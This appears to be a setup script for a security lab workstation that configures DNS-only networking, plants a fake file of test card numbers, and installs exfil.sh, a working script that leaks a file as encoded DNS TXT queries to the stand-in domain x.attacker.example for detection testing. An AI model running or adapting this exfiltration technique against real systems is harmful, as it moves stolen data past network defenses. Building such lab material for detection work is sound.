# ws1: a staff laptop in the office. It has no way to the internet except DNS, which it sends to the
# office resolver. Later in the lab it is the "compromised" host that tunnels and exfiltrates.
set -e
ip addr add 192.168.50.10/24 dev eth1
ip route del default 2>/dev/null || true
ip route add default via 192.168.50.1
printf 'nameserver 192.168.50.2\n' > /etc/resolv.conf
sysctl -qw net.ipv6.conf.all.disable_ipv6=1 2>/dev/null || true

# A file an attacker on this host would want to steal (a lab fake, not real data).
mkdir -p /root/stolen
cat > /root/stolen/customers.csv <<'CSV'
name,card,expiry
Ada Nwosu,4111111111111111,01/27
Bo Perez,4012888888881881,02/28
Cai Wen,5555555555554444,03/29
Dov Katz,4222222222222,04/27
Eli Mwangi,378282246310005,05/28
Fay Oni,6011111111111117,06/29
Gus Rao,4111111111111111,07/27
Hana Sato,4012888888881881,08/28
Ivo Lind,5555555555554444,09/29
Jae Kim,4222222222222,10/27
Kit Ba,378282246310005,11/28
Lee Fox,6011111111111117,12/29
Mae Diaz,4111111111111111,01/27
Nia Roy,4012888888881881,02/28
Omar Ali,5555555555554444,03/29
Pia Luz,4222222222222,04/27
Qi Han,378282246310005,05/28
Rex Vo,6011111111111117,06/29
Sia Toure,4111111111111111,07/27
Ted Ng,4012888888881881,08/28
Uma Dev,5555555555554444,09/29
Val Cruz,4222222222222,10/27
Wes Bo,378282246310005,11/28
Xia Lin,6011111111111117,12/29
Yas Erol,4111111111111111,01/27
Zoe Park,4012888888881881,02/28
Ann Berg,5555555555554444,03/29
Bud Case,4222222222222,04/27
Cleo Max,378282246310005,05/28
Dan Ruiz,6011111111111117,06/29
CSV

# exfil.sh (ours): the lab's defense test runs it. It sends a file out as DNS queries, one chunk of the
# file per query, encoded in the query name under the attacker's domain. No tunnelling tool: just DNS
# lookups through whatever resolver /etc/resolv.conf names. Detections key on exactly this shape.
cat > /root/exfil.sh <<'XFIL'
#!/bin/sh
# exfil.sh FILE [DOMAIN] [RESOLVER]
# Encode FILE (base64, then base32) and send it as a series of DNS TXT lookups:
#   <40 chars of data>.<seq>.<DOMAIN>   e.g. ONNFOODH....0047.x.attacker.example
# Each lookup leaves on the wire as a normal-looking DNS query; the attacker's authoritative server
# logs the labels and reassembles the file. Nothing here is hidden; read it, then run it.
set -eu
file=${1:?usage: exfil.sh FILE [DOMAIN] [RESOLVER]}
domain=${2:-x.attacker.example}
server=${3:-}       # empty: use the system resolver; otherwise dig @server (direct, bypassing it)
b32=$(base64 "$file" | tr -d '\n' | python3 -c 'import sys,base64; sys.stdout.write(base64.b32encode(sys.stdin.buffer.read()).decode().rstrip("="))')
i=0; off=0; len=${#b32}
while [ "$off" -lt "$len" ]; do
  chunk=$(printf '%s' "$b32" | cut -c$((off+1))-$((off+40)))
  seq=$(printf '%04d' "$i")
  name="$chunk.$seq.$domain"
  if [ -n "$server" ]; then dig +tries=1 +time=2 +short "@$server" "$name" TXT >/dev/null 2>&1 || true
  else dig +tries=1 +time=2 +short "$name" TXT >/dev/null 2>&1 || true; fi
  i=$((i+1)); off=$((off+40))
done
echo "sent $i DNS queries carrying $len base32 characters of $file"
XFIL
chmod +x /root/exfil.sh
echo ws1 ready
